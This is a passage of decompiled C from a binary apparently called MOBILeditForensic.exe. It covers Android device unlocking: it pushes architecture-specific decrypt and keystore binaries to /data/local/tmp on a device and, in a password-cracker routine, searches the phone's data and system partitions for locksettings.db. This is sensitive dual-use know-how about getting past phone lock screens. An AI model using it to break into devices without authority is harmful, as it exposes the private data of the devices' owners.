    QJsonObject::~QJsonObject(local_40);
  }
  return uVar2;
}


/* [VA: 0x140410c80 | MOBILeditForensic.exe.c:665895] */
undefined8 FUN_140410c80(longlong param_1)

{
  uint *puVar1;
  int *piVar2;
  longlong *plVar3;
  QString *this;
  longlong *plVar4;
  uint uVar5;
  undefined2 uVar6;
  void *pvVar7;
  bool bVar8;
  int iVar9;
  QObject *pQVar10;
  longlong lVar11;
  undefined8 *puVar12;
  QTextStream *pQVar13;
  longlong *plVar14;
  void **ppvVar15;
  void **ppvVar16;
  undefined2 *puVar17;
  QString *pQVar18;
  QRegularExpressionMatch *this_00;
  QByteArray *pQVar19;
  QString *pQVar20;
  void *pvVar21;
  QTypedArrayData<> *local_res10;
  Data *local_res18;
  QTypedArrayData<> *local_res20;
  Data **ppDVar22;
  undefined8 uVar23;
  ulonglong uVar24;
  ulonglong uVar25;
  QTypedArrayData<> *local_228;
  undefined8 *local_220;
  QByteArray local_218 [8];
  basic_string<> local_210 [8];
  QObject *local_208;
  longlong *plStack_200;
  longlong local_1f8;
  longlong *local_1f0;
  undefined *local_1e8;
  QString local_1e0 [8];
  undefined2 local_1d8;
  undefined6 uStack_1d6;
  undefined4 local_1d0;
  undefined8 local_1c8;
  longlong *local_1c0;
  QTypedArrayData<> *local_1b8;
  undefined8 local_1b0;
  QRegularExpressionMatch local_1a8 [8];
  QString local_1a0 [8];
  longlong local_198;
  undefined4 local_190;
  undefined8 local_188;
  longlong *plStack_180;
  longlong local_178 [20];
  undefined8 local_d8 [20];
  
  pQVar10 = (QObject *)0x0;
  local_res10 = (QTypedArrayData<> *)((ulonglong)local_res10 & 0xffffffff00000000);
  if (DAT_143664900 == (QObject *)0x0) {
    local_1e8 = &DAT_1436649d8;
    local_1e0[0] = (QString)0x1;
    EnterCriticalSection((LPCRITICAL_SECTION)&DAT_1436649d8);
    if (DAT_143664900 == (QObject *)0x0) {
      local_208 = (QObject *)FUN_140e361a4(0x50);
      if (local_208 != (QObject *)0x0) {
        pQVar10 = FUN_140531310(local_208);
      }
      DAT_143664a00 = 1;
      DAT_143664900 = pQVar10;
    }
    LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_1436649d8);
  }
  pQVar10 = DAT_143664900;
  local_res10 = QString::fromAscii_helper("UNL",3);
  FUN_140533060((longlong)pQVar10,&local_1f8,(QString *)&local_res10);
  QString::~QString((QString *)&local_res10);
  if (local_1f8 == 0) {
    lVar11 = FUN_1400e1f80();
    puVar12 = FUN_140565240(lVar11,&local_220,2,
                            "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AndroidDeviceBinaryCommunication.cpp"
                            ,0xbe);
    pQVar13 = QTextStream::operator<<((QTextStream *)*puVar12,"Unlocking package not available");
    if (local_220 != (undefined8 *)0x0) {
      pQVar13 = (QTextStream *)(**(code **)*local_220)(local_220,1);
    }
    if (local_1f0 != (longlong *)0x0) {
      LOCK();
      puVar1 = (uint *)(local_1f0 + 1);
      uVar5 = *puVar1;
      pQVar13 = (QTextStream *)(ulonglong)uVar5;
      *puVar1 = *puVar1 - 1;
      UNLOCK();
      if (uVar5 == 1) {
        pQVar13 = (QTextStream *)(**(code **)*local_1f0)(local_1f0);
        LOCK();
        piVar2 = (int *)((longlong)local_1f0 + 0xc);
        iVar9 = *piVar2;
        *piVar2 = *piVar2 + -1;
        UNLOCK();
        if (iVar9 == 1) {
          pQVar13 = (QTextStream *)(**(code **)(*local_1f0 + 8))(local_1f0);
        }
      }
    }
    return (ulonglong)pQVar13 & 0xffffffffffffff00;
  }
  local_res18 = (Data *)shared_null_exref;
  plVar3 = (longlong *)(param_1 + 8);
  plVar14 = (longlong *)FUN_140399190(plVar3);
  puVar12 = FUN_1405963f0(&local_220);
  local_res10 = (QTypedArrayData<> *)((ulonglong)local_res10 & 0xffffffff00000000);
  uVar25 = 0;
  ppDVar22 = &local_res18;
  puVar12 = (undefined8 *)FUN_140bbbdf0(plVar14,&local_208,(int *)&local_res10,puVar12,ppDVar22,0,0)
  ;
  FUN_1401191c0((longlong *)*puVar12);
  if (plStack_200 != (longlong *)0x0) {
    LOCK();
    plVar14 = plStack_200 + 1;
    lVar11 = *plVar14;
    *(int *)plVar14 = (int)*plVar14 + -1;
    UNLOCK();
    if ((int)lVar11 == 1) {
      (**(code **)*plStack_200)(plStack_200);
      LOCK();
      piVar2 = (int *)((longlong)plStack_200 + 0xc);
      iVar9 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar9 == 1) {
        (**(code **)(*plStack_200 + 8))(plStack_200);
      }
    }
  }
  FUN_14010aaa0(&local_220);
  if (1 < *(uint *)local_res18) {
    FUN_14040fa50((QListData *)&local_res18,*(uint *)(local_res18 + 4));
  }
  ppvVar15 = QListData::begin((QListData *)&local_res18);
  if (1 < *(uint *)local_res18) {
    FUN_14040fa50((QListData *)&local_res18,*(uint *)(local_res18 + 4));
  }
  ppvVar16 = QListData::end((QListData *)&local_res18);
  for (; ppvVar15 != ppvVar16; ppvVar15 = ppvVar15 + 1) {
    bVar8 = QString::operator==((QString *)((longlong)*ppvVar15 + 8),"tmp");
    if (bVar8) {
      QString::operator=((QString *)(param_1 + 0x20),"/tmp");
      break;
    }
  }
  this = (QString *)(param_1 + 0x20);
  if (*(int *)(*(longlong *)this + 4) == 0) {
    QString::operator=(this,"/data/local/tmp/compelson_data");
  }
  local_res20 = QString::fromAscii_helper("decrypt%2\\/(common|%1)\\/.*",0x1a);
  if (*(int *)(param_1 + 0x18) == 1) {
    puVar17 = (undefined2 *)QChar::QChar((QChar *)&local_res10,0x20);
    uVar6 = *puVar17;
    local_228 = QString::fromAscii_helper("keystore",8);
    uVar23 = CONCAT62((int6)((ulonglong)ppDVar22 >> 0x10),uVar6);
    pQVar18 = (QString *)QString::arg((QString *)&local_res20,&local_220,&local_228,0,uVar23);
    QString::operator=((QString *)&local_res20,pQVar18);
    QString::~QString((QString *)&local_220);
  }
  else {
    puVar17 = (undefined2 *)QChar::QChar((QChar *)&local_res10,0x20);
    uVar6 = *puVar17;
    local_228 = QString::fromAscii_helper("decrypt",7);
    uVar23 = CONCAT62((int6)((ulonglong)ppDVar22 >> 0x10),uVar6);
    pQVar18 = (QString *)QString::arg((QString *)&local_res20,&local_220,&local_228,0,uVar23);
    QString::operator=((QString *)&local_res20,pQVar18);
    QString::~QString((QString *)&local_220);
  }
  QString::~QString((QString *)&local_228);
  plVar14 = (longlong *)FUN_140399190(plVar3);
  local_228 = QString::fromAscii_helper("getprop.txt",0xb);
  puVar12 = FUN_14059d250(&local_1e8,(QString *)&local_228);
  local_res10 = (QTypedArrayData<> *)CONCAT44(local_res10._4_4_,0x20001);
  FUN_140bbc330(plVar14,(longlong *)&local_1d8,(int *)&local_res10,(longlong)puVar12);
  QString::~QString(local_1e0);
  FUN_14010aaa0(&local_1e8);
  QString::~QString((QString *)&local_228);
  local_190 = local_1d0;
  if (local_1c0 != (longlong *)0x0) {
    LOCK();
    *(int *)(local_1c0 + 1) = (int)local_1c0[1] + 1;
    UNLOCK();
  }
  local_188 = local_1c8;
  plStack_180 = local_1c0;
  if (*(longlong *)(param_1 + 0x10) != 0) {
    LOCK();
    piVar2 = (int *)(*(longlong *)(param_1 + 0x10) + 8);
    *piVar2 = *piVar2 + 1;
    UNLOCK();
  }
  local_208 = (QObject *)*plVar3;
  plStack_200 = *(longlong **)(param_1 + 0x10);
  FUN_140beb000(local_218,(longlong *)&local_208,&local_198,puVar12);
  iVar9 = QByteArray::indexOf(local_218,"arm64-v8a",0);
  if (iVar9 == -1) {
    puVar17 = (undefined2 *)QChar::QChar((QChar *)&local_res10,0x20);
    uVar6 = *puVar17;
    local_228 = QString::fromAscii_helper("32",2);
    uVar24 = CONCAT62((int6)((ulonglong)uVar23 >> 0x10),uVar6);
    pQVar18 = (QString *)QString::arg((QString *)&local_res20,&local_220,&local_228,0,uVar24);
    QString::operator=((QString *)&local_res20,pQVar18);
    QString::~QString((QString *)&local_220);
  }
  else {
    puVar17 = (undefined2 *)QChar::QChar((QChar *)&local_res10,0x20);
    uVar6 = *puVar17;
    local_228 = QString::fromAscii_helper("64",2);
    uVar24 = CONCAT62((int6)((ulonglong)uVar23 >> 0x10),uVar6);
    pQVar18 = (QString *)QString::arg((QString *)&local_res20,&local_220,&local_228,0,uVar24);
    QString::operator=((QString *)&local_res20,pQVar18);
    QString::~QString((QString *)&local_220);
  }
  QString::~QString((QString *)&local_228);
  QByteArray::~QByteArray(local_218);
  plVar14 = local_1c0;
  if (local_1c0 != (longlong *)0x0) {
    LOCK();
    plVar4 = local_1c0 + 1;
    lVar11 = *plVar4;
    *(int *)plVar4 = (int)*plVar4 + -1;
    UNLOCK();
    if ((int)lVar11 == 1) {
      (**(code **)*local_1c0)(local_1c0);
      LOCK();
      piVar2 = (int *)((longlong)plVar14 + 0xc);
      iVar9 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar9 == 1) {
        (**(code **)(*plVar14 + 8))(plVar14);
      }
    }
  }
  QRegularExpression::QRegularExpression((QRegularExpression *)&local_220,&local_res20,0);
  FUN_14052d7f0(local_1f8,local_178);
  while( true ) {
    puVar12 = FUN_14052e710(local_1f8,local_d8);
    bVar8 = FUN_1403633c0((longlong)local_178,puVar12);
    if (!bVar8) break;
    plVar14 = FUN_140363690(local_178);
    plVar14 = FUN_14036c980((longlong)plVar14,&local_1b0);
    FUN_1403603b0(plVar14,&local_1d8,0x2f);
    QString::fromStdWString(local_210);
    if (&DAT_00000007 < local_1c0) {
      pvVar7 = (void *)CONCAT62(uStack_1d6,local_1d8);
      pvVar21 = pvVar7;
      if ((0xfff < (longlong)local_1c0 * 2 + 2U) &&
         (pvVar21 = *(void **)((longlong)pvVar7 + -8),
         0x1f < (ulonglong)((longlong)pvVar7 + (-8 - (longlong)pvVar21)))) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      thunk_FUN_140e3676c(pvVar21);
    }
    local_1c8 = 0;
    local_1c0 = (longlong *)&DAT_00000007;
    local_1d8 = 0;
    FUN_14035f140(&local_1b0);
    uVar25 = uVar25 & 0xffffffff00000000;
    uVar24 = uVar24 & 0xffffffff00000000;
    this_00 = (QRegularExpressionMatch *)
              QRegularExpression::match
                        ((QRegularExpression *)&local_220,local_1a8,local_210,0,uVar24,uVar25);
    bVar8 = QRegularExpressionMatch::hasMatch(this_00);
    QRegularExpressionMatch::~QRegularExpressionMatch(local_1a8);
    if (bVar8) {
      lVar11 = FUN_140399190(plVar3);
      pQVar19 = FUN_14052ea70(local_1f8,(QByteArray *)&local_208,(QString *)local_210);
      local_1b8 = QString::fromAscii_helper("/",1);
      iVar9 = QString::lastIndexOf((QString *)local_210,(QString *)&local_1b8,-1,1);
      pQVar18 = (QString *)QString::mid((QString *)local_210,(int)&local_1e8,iVar9 + 1);
      QString::QString((QString *)&local_228,this);
      local_res10._0_4_ = 1;
      pQVar20 = (QString *)QString::fromUtf8((char *)local_1a0,0x419069d8);
      QString::append((QString *)&local_228,pQVar20);
      QString::~QString(local_1a0);
      QString::QString((QString *)local_218,(QString *)&local_228);
      local_res10 = (QTypedArrayData<> *)CONCAT44(local_res10._4_4_,3);
      QString::append((QString *)local_218,pQVar18);
      FUN_140bdeb80(lVar11,(QString *)local_218,pQVar19,0x1ed);
      QString::~QString((QString *)local_218);
      QString::~QString((QString *)&local_228);
      QString::~QString((QString *)&local_1e8);
      QString::~QString((QString *)&local_1b8);
      QByteArray::~QByteArray((QByteArray *)&local_208);
    }
    QString::~QString((QString *)local_210);
    FUN_140363930(local_178);
  }
  FUN_140362ad0((longlong)local_178);
  QRegularExpression::~QRegularExpression((QRegularExpression *)&local_220);
  QString::~QString((QString *)&local_res20);
  uVar5 = *(uint *)local_res18;
  uVar25 = (ulonglong)uVar5;
  if (uVar5 != 0) {
    if (uVar5 == 0xffffffff) goto LAB_1404115d8;
    LOCK();
    iVar9 = *(int *)local_res18;
    *(int *)local_res18 = *(int *)local_res18 + -1;
    UNLOCK();
    iVar9 = iVar9 + -1;
    uVar25 = (ulonglong)CONCAT31((int3)((uint)iVar9 >> 8),iVar9 != 0);
    if (iVar9 != 0) goto LAB_1404115d8;
  }
  uVar25 = FUN_14040f310(&local_res18,local_res18);
LAB_1404115d8:
  if (local_1f0 != (longlong *)0x0) {
    LOCK();
    puVar1 = (uint *)(local_1f0 + 1);
    uVar5 = *puVar1;
    uVar25 = (ulonglong)uVar5;
    *puVar1 = *puVar1 - 1;
    UNLOCK();
    if (uVar5 == 1) {
      uVar25 = (**(code **)*local_1f0)(local_1f0);
      LOCK();
      piVar2 = (int *)((longlong)local_1f0 + 0xc);
      iVar9 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar9 == 1) {
        uVar25 = (**(code **)(*local_1f0 + 8))(local_1f0);
      }
    }
  }
  return CONCAT71((int7)(uVar25 >> 8),1);
}


/* [VA: 0x1404116c0 | MOBILeditForensic.exe.c:666234] */
void FUN_1404116c0(longlong param_1,QJsonObject *param_2)

{
  longlong *plVar1;
  ushort uVar2;
  longlong *plVar3;
  QJsonDocument *this;
  QByteArray *pQVar4;
  longlong lVar5;
  undefined8 *puVar6;
  longlong *plVar7;
  QByteArray local_res8 [8];
  longlong *local_res18;
  QByteArray local_res20 [8];
  QJsonDocument local_48 [8];
  QByteArray *local_40;
  longlong *local_38;
  undefined8 local_30 [3];
  
  if (*(short *)(param_1 + 0x1e) != 0) {
    local_40 = local_res8;
    this = (QJsonDocument *)QJsonDocument::QJsonDocument(local_48,param_2);
    pQVar4 = (QByteArray *)QJsonDocument::toJson(this,(JsonFormat)local_res20);
    pQVar4 = (QByteArray *)QByteArray::QByteArray((QByteArray *)&local_res18,pQVar4);
    pQVar4 = QByteArray::append(pQVar4,"\n");
    QByteArray::QByteArray(local_res8,pQVar4);
    QByteArray::~QByteArray((QByteArray *)&local_res18);
    uVar2 = *(ushort *)(param_1 + 0x1e);
    lVar5 = FUN_140399190((longlong *)(param_1 + 8));
    plVar3 = *(longlong **)(lVar5 + 0x48);
    local_38 = plVar3;
    if (plVar3 == (longlong *)0x0) {
      plVar7 = FUN_140344f90(&local_res18);
      plVar7 = (longlong *)FUN_140111c70(plVar7);
      if (local_res18 != (longlong *)0x0) {
        LOCK();
        plVar1 = local_res18 + 2;
        lVar5 = *plVar1;
        *(int *)plVar1 = (int)*plVar1 + -1;
        UNLOCK();
        if (((int)lVar5 == 1) && (local_res18 != (longlong *)0x0)) {
          (**(code **)(*local_res18 + 0x18))(local_res18,1);
        }
      }
    }
    else {
      LOCK();
      *(int *)(plVar3 + 2) = (int)plVar3[2] + 1;
      UNLOCK();
      plVar7 = plVar3;
    }
    puVar6 = FUN_140344b60(plVar7,local_30);
    FUN_140348040(puVar6,0xa00000b,(uint)uVar2,local_res8);
    if (plVar3 != (longlong *)0x0) {
      LOCK();
      plVar7 = plVar3 + 2;
      lVar5 = *plVar7;
      *(int *)plVar7 = (int)*plVar7 + -1;
      UNLOCK();
      if ((int)lVar5 == 1) {
        (**(code **)(*plVar3 + 0x18))(plVar3,1);
      }
    }
    QByteArray::~QByteArray(local_res20);
    QJsonDocument::~QJsonDocument(local_48);
  }
  return;
}


/* [VA: 0x140411840 | MOBILeditForensic.exe.c:666305] */
void FUN_140411840(QString *param_1)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  longlong *plVar4;
  longlong lVar5;
  
  plVar4 = *(longlong **)(param_1 + 0x10);
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar1 = plVar4 + 1;
    lVar5 = *plVar1;
    *(int *)plVar1 = (int)*plVar1 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar2 = (int *)((longlong)plVar4 + 0xc);
      iVar3 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
                    // WARNING: Could not recover jumptable at 0x000140411899. Too many branches
                    // WARNING: Treating indirect jump as call
  QString::~QString(param_1);
  return;
}


/* [VA: 0x1404118a0 | MOBILeditForensic.exe.c:666341] */
void FUN_1404118a0(QString *param_1)

{
  FUN_140411840(param_1 + 0x48);
  FUN_140411840(param_1 + 0x30);
  FUN_140411840(param_1 + 0x18);
  FUN_140411840(param_1);
  return;
}


/* [VA: 0x1404118e0 | MOBILeditForensic.exe.c:666353] */
undefined8 * FUN_1404118e0(undefined8 param_1,undefined8 *param_2)

{
  *param_2 = std::_Func_impl_no_alloc<>::vftable;
  return param_2;
}


/* [VA: 0x1404118f0 | MOBILeditForensic.exe.c:666362] */
undefined8 * FUN_1404118f0(longlong param_1,undefined8 *param_2)

{
  *param_2 = std::_Func_impl_no_alloc<>::vftable;
  param_2[1] = *(undefined8 *)(param_1 + 8);
  return param_2;
}


/* [VA: 0x140411910 | MOBILeditForensic.exe.c:666372] */
undefined8 * FUN_140411910(undefined8 param_1,undefined8 *param_2)

{
  *param_2 = std::_Func_impl_no_alloc<>::vftable;
  return param_2;
}


/* [VA: 0x140411920 | MOBILeditForensic.exe.c:666381] */
undefined8 * FUN_140411920(longlong param_1,undefined8 *param_2)

{
  *param_2 = std::_Func_impl_no_alloc<>::vftable;
  param_2[1] = *(undefined8 *)(param_1 + 8);
  return param_2;
}


/* [VA: 0x140411940 | MOBILeditForensic.exe.c:666391] */
void FUN_140411940(void *param_1,char param_2)

{
  if (param_2 != '\0') {
    thunk_FUN_140e3676c(param_1);
    return;
  }
  return;
}


/* [VA: 0x140411950 | MOBILeditForensic.exe.c:666403] */
void FUN_140411950(void *param_1,char param_2)

{
  if (param_2 != '\0') {
    thunk_FUN_140e3676c(param_1);
    return;
  }
  return;
}


/* [VA: 0x140411960 | MOBILeditForensic.exe.c:666415] */
void FUN_140411960(void *param_1,char param_2)

{
  if (param_2 != '\0') {
    thunk_FUN_140e3676c(param_1);
    return;
  }
  return;
}


/* [VA: 0x140411970 | MOBILeditForensic.exe.c:666427] */
void FUN_140411970(void *param_1,char param_2)

{
  if (param_2 != '\0') {
    thunk_FUN_140e3676c(param_1);
    return;
  }
  return;
}


/* [VA: 0x140411980 | MOBILeditForensic.exe.c:666439] */
void FUN_140411980(void)

{
  return;
}


/* [VA: 0x140411990 | MOBILeditForensic.exe.c:666447] */
void FUN_140411990(longlong param_1,QListData *param_2)

{
  int iVar1;
  void **ppvVar2;
  
  ppvVar2 = QListData::at(param_2,0);
  iVar1 = QVariant::toInt(*ppvVar2,(bool *)0x0);
  *(int *)(*(longlong *)(param_1 + 8) + 0x14) = iVar1;
  return;
}


/* [VA: 0x1404119c0 | MOBILeditForensic.exe.c:666461] */
void FUN_1404119c0(void)

{
  return;
}


/* [VA: 0x1404119d0 | MOBILeditForensic.exe.c:666469] */
void FUN_1404119d0(longlong param_1,QListData *param_2)

{
  int iVar1;
  void **ppvVar2;
  
  ppvVar2 = QListData::at(param_2,0);
  iVar1 = QVariant::toInt(*ppvVar2,(bool *)0x0);
  *(int *)(*(longlong *)(param_1 + 8) + 0x10) = iVar1;
  return;
}


/* [VA: 0x140411a00 | MOBILeditForensic.exe.c:666483] */
longlong FUN_140411a00(longlong param_1)

{
  return param_1 + 8;
}


/* [VA: 0x140411a10 | MOBILeditForensic.exe.c:666491] */
longlong FUN_140411a10(longlong param_1)

{
  return param_1 + 8;
}


/* [VA: 0x140411a20 | MOBILeditForensic.exe.c:666499] */
longlong FUN_140411a20(longlong param_1)

{
  return param_1 + 8;
}


/* [VA: 0x140411a30 | MOBILeditForensic.exe.c:666507] */
longlong FUN_140411a30(longlong param_1)

{
  return param_1 + 8;
}


/* [VA: 0x140411a40 | MOBILeditForensic.exe.c:666515] */
undefined8 * FUN_140411a40(undefined8 param_1,undefined8 *param_2)

{
  *param_2 = std::_Func_impl_no_alloc<>::vftable;
  return param_2;
}


/* [VA: 0x140411a50 | MOBILeditForensic.exe.c:666524] */
undefined8 * FUN_140411a50(longlong param_1,undefined8 *param_2)

{
  *param_2 = std::_Func_impl_no_alloc<>::vftable;
  param_2[1] = *(undefined8 *)(param_1 + 8);
  return param_2;
}


/* [VA: 0x140411a70 | MOBILeditForensic.exe.c:666534] */
undefined8 * FUN_140411a70(undefined8 param_1,undefined8 *param_2)

{
  *param_2 = std::_Func_impl_no_alloc<>::vftable;
  return param_2;
}


/* [VA: 0x140411a80 | MOBILeditForensic.exe.c:666543] */
undefined8 * FUN_140411a80(longlong param_1,undefined8 *param_2)

{
  *param_2 = std::_Func_impl_no_alloc<>::vftable;
  param_2[1] = *(undefined8 *)(param_1 + 8);
  return param_2;
}


/* [VA: 0x140411aa0 | MOBILeditForensic.exe.c:666553] */
TypeDescriptor * FUN_140411aa0(void)

{
  return &`protected:_bool___cdecl_qunlocking::CPasswordCracker::getPasswordDetailsAndroid(qutils::CNonNullPtr<>,unsigned_int)___ptr64'
          ::__l3::<lambda_1>::RTTI_Type_Descriptor;
}


/* [VA: 0x140411ab0 | MOBILeditForensic.exe.c:666562] */
TypeDescriptor * FUN_140411ab0(void)

{
  return &`protected:_bool___cdecl_qunlocking::CPasswordCracker::getPasswordDetailsAndroid(qutils::CNonNullPtr<>,unsigned_int)___ptr64'
          ::__l3::<lambda_2>::RTTI_Type_Descriptor;
}


/* [VA: 0x140411ac0 | MOBILeditForensic.exe.c:666571] */
TypeDescriptor * FUN_140411ac0(void)

{
  return &`protected:_bool___cdecl_qunlocking::CPasswordCracker::getPasswordDetailsAndroid(qutils::CNonNullPtr<>,unsigned_int)___ptr64'
          ::__l3::<lambda_3>::RTTI_Type_Descriptor;
}


/* [VA: 0x140411ad0 | MOBILeditForensic.exe.c:666580] */
TypeDescriptor * FUN_140411ad0(void)

{
  return &`protected:_bool___cdecl_qunlocking::CPasswordCracker::getPasswordDetailsAndroid(qutils::CNonNullPtr<>,unsigned_int)___ptr64'
          ::__l3::<lambda_4>::RTTI_Type_Descriptor;
}


/* [VA: 0x140411ae0 | MOBILeditForensic.exe.c:666589] */
undefined8 *
FUN_140411ae0(undefined8 param_1,undefined8 *param_2,longlong *param_3,undefined8 param_4)

{
  int *piVar1;
  QString *pQVar2;
  longlong *plVar3;
  longlong *plVar4;
  bool bVar5;
  bool bVar6;
  bool bVar7;
  longlong lVar8;
  Data *pDVar9;
  int iVar10;
  longlong *plVar11;
  QListData *pQVar12;
  undefined8 *puVar13;
  void **ppvVar14;
  void **ppvVar15;
  void *pvVar16;
  undefined8 *puVar17;
  undefined8 *puVar18;
  QString *pQVar19;
  size_t sVar20;
  QString *pQVar21;
  undefined8 uVar22;
  code *pcVar23;
  undefined ***pppuVar24;
  undefined8 *local_res20;
  Data *local_210;
  QTypedArrayData<> *local_208;
  longlong *local_200;
  undefined **local_1f8;
  undefined4 local_1f0;
  undefined8 local_1e8;
  QString *pQStack_1e0;
  Data *local_1d8;
  longlong *local_1d0;
  QTypedArrayData<> *local_1c8;
  longlong *local_1c0;
  undefined8 local_1b8;
  undefined4 local_1b0;
  QTypedArrayData<> *local_1a8;
  QTypedArrayData<> *local_1a0;
  QTypedArrayData<> *local_198;
  undefined **local_190;
  undefined4 local_188;
  undefined8 local_180;
  QString *pQStack_178;
  undefined **local_170;
  undefined4 local_168;
  undefined8 local_160;
  QString *pQStack_158;
  undefined **local_150;
  undefined4 local_148;
  undefined8 local_140;
  QString *pQStack_138;
  undefined **local_130;
  undefined4 local_128;
  undefined8 local_120;
  QString *pQStack_118;
  QString local_108 [8];
  undefined8 local_100;
  longlong *local_f8;
  QString local_f0 [8];
  undefined8 local_e8;
  longlong *plStack_e0;
  QString local_d8 [8];
  undefined8 local_d0;
  longlong *local_c8;
  QString local_c0 [8];
  undefined8 local_b8;
  longlong *plStack_b0;
  undefined **local_a8 [3];
  QByteArray local_90 [8];
  QString local_88 [8];
  QDateTime local_80 [8];
  QDateTime local_78 [8];
  QDateTime local_70 [16];
  QByteArray local_60 [16];
  void *local_50 [3];
  
  puVar18 = (undefined8 *)0x0;
  local_1b0 = 0;
  bVar5 = false;
  bVar6 = false;
  local_res20 = (undefined8 *)((ulonglong)local_res20 & 0xffffffffffffff00);
  bVar7 = false;
  local_130 = (undefined **)0x0;
  local_128 = 0xffffffff;
  local_120 = 0;
  pQStack_118 = (QString *)0x0;
  local_150 = (undefined **)0x0;
  local_148 = 0xffffffff;
  local_140 = 0;
  pQStack_138 = (QString *)0x0;
  local_170 = (undefined **)0x0;
  local_168 = 0xffffffff;
  local_160 = 0;
  pQStack_158 = (QString *)0x0;
  local_190 = (undefined **)0x0;
  local_188 = 0xffffffff;
  local_180 = 0;
  pQStack_178 = (QString *)0x0;
  local_210 = (Data *)shared_null_exref;
  plVar11 = (longlong *)FUN_140111d50(param_3,param_2,param_3,param_4);
  local_1a0 = QString::fromAscii_helper("data",4);
  local_198 = QString::fromAscii_helper("system",6);
  local_1d8 = (Data *)shared_null_exref;
  if (*(int *)(shared_null_exref + 4) < 2) {
    if (*(uint *)shared_null_exref < 2) {
      QListData::realloc((QListData *)&local_1d8,2);
    }
    else {
      FUN_1401108f0((QListData *)&local_1d8,2);
    }
  }
  for (pQVar21 = (QString *)&local_1a0; pQVar21 != (QString *)&local_190; pQVar21 = pQVar21 + 8) {
    FUN_14010cec0((QListData *)&local_1d8,pQVar21);
  }
  pQVar12 = FUN_140596360((QListData *)&local_208,(QListData *)&local_1d8);
  local_1b8 = (QTypedArrayData<> *)((ulonglong)local_1b8._4_4_ << 0x20);
  puVar13 = (undefined8 *)FUN_140bbbdf0(plVar11,&local_1c8,(int *)&local_1b8,pQVar12,0,&local_210,0)
  ;
  (**(code **)(*(longlong *)*puVar13 + 0xa8))();
  plVar11 = local_1c0;
  if (local_1c0 != (longlong *)0x0) {
    LOCK();
    plVar4 = local_1c0 + 1;
    lVar8 = *plVar4;
    *(int *)plVar4 = (int)*plVar4 + -1;
    UNLOCK();
    if ((int)lVar8 == 1) {
      (**(code **)*local_1c0)(local_1c0);
      LOCK();
      piVar1 = (int *)((longlong)plVar11 + 0xc);
      iVar10 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar10 == 1) {
        (**(code **)(*plVar11 + 8))(plVar11);
      }
    }
  }
  FUN_14010aaa0(&local_208);
  pDVar9 = local_1d8;
  if (*(int *)local_1d8 == 0) {
LAB_140411cee:
    pQVar21 = (QString *)(local_1d8 + ((longlong)*(int *)(local_1d8 + 8) + 2) * 8);
    pQVar19 = (QString *)(local_1d8 + ((longlong)*(int *)(local_1d8 + 0xc) + 2) * 8);
    while (pQVar19 != pQVar21) {
      pQVar19 = pQVar19 + -8;
      QString::~QString(pQVar19);
    }
    QListData::dispose(pDVar9);
  }
  else if (*(int *)local_1d8 != -1) {
    LOCK();
    *(int *)local_1d8 = *(int *)local_1d8 + -1;
    UNLOCK();
    if (*(int *)local_1d8 == 0) goto LAB_140411cee;
  }
  pQVar21 = (QString *)&DAT_00000008;
  uVar22 = 2;
  pcVar23 = ~QString_exref;
  _eh_vector_destructor_iterator_(&local_1a0,8,2,~QString_exref);
  if (1 < *(uint *)local_210) {
    pQVar21 = (QString *)(ulonglong)*(uint *)(local_210 + 4);
    FUN_14015c320((QListData *)&local_210,*(uint *)(local_210 + 4));
  }
  ppvVar14 = QListData::begin((QListData *)&local_210);
  if (1 < *(uint *)local_210) {
    pQVar21 = (QString *)(ulonglong)*(uint *)(local_210 + 4);
    FUN_14015c320((QListData *)&local_210,*(uint *)(local_210 + 4));
  }
  ppvVar15 = QListData::end((QListData *)&local_210);
  for (; ppvVar14 != ppvVar15; ppvVar14 = ppvVar14 + 1) {
    puVar13 = *ppvVar14;
    local_1f8 = (undefined **)*puVar13;
    local_1f0 = *(undefined4 *)(puVar13 + 1);
    if (puVar13[3] != 0) {
      LOCK();
      piVar1 = (int *)(puVar13[3] + 8);
      *piVar1 = *piVar1 + 1;
      UNLOCK();
    }
    local_1e8 = puVar13[2];
    pQStack_1e0 = (QString *)puVar13[3];
    plVar11 = (longlong *)FUN_140111d50(param_3,pQVar21,uVar22,pcVar23);
    pcVar23 = (code *)CONCAT71((int7)((ulonglong)pcVar23 >> 8),1);
    pQVar21 = (QString *)FUN_140bbb500(plVar11,local_88,(longlong *)&local_1f8,'\x01');
    QString::QString((QString *)&local_1d8,pQVar21);
    FUN_14014ff90(local_50,local_50,*(longlong **)((longlong)local_50[0] + 8));
    thunk_FUN_140e3676c(local_50[0]);
    QByteArray::~QByteArray(local_60);
    QDateTime::~QDateTime(local_70);
    QDateTime::~QDateTime(local_78);
    QDateTime::~QDateTime(local_80);
    QString::~QString(local_88);
    local_1a8 = QString::fromAscii_helper("locksettings.db",0xf);
    uVar22 = 0;
    pQVar21 = (QString *)&local_1a8;
    iVar10 = QString::compare((QString *)&local_1d8,pQVar21,0);
    QString::~QString((QString *)&local_1a8);
    pQVar19 = pQStack_118;
    if (iVar10 == 0) {
      bVar5 = true;
      local_130 = local_1f8;
      local_128 = local_1f0;
      if (pQStack_1e0 != (QString *)0x0) {
        LOCK();
        *(int *)(pQStack_1e0 + 8) = *(int *)(pQStack_1e0 + 8) + 1;
        UNLOCK();
      }
      local_120 = local_1e8;
      pQStack_118 = pQStack_1e0;
      if (pQVar19 != (QString *)0x0) {
        LOCK();
        pQVar2 = pQVar19 + 8;
        iVar10 = *(int *)pQVar2;
        *(int *)pQVar2 = *(int *)pQVar2 + -1;
        UNLOCK();
        if (iVar10 == 1) {
          (*(code *)**(undefined8 **)pQVar19)(pQVar19);
          LOCK();
          pQVar2 = pQVar19 + 0xc;
          iVar10 = *(int *)pQVar2;
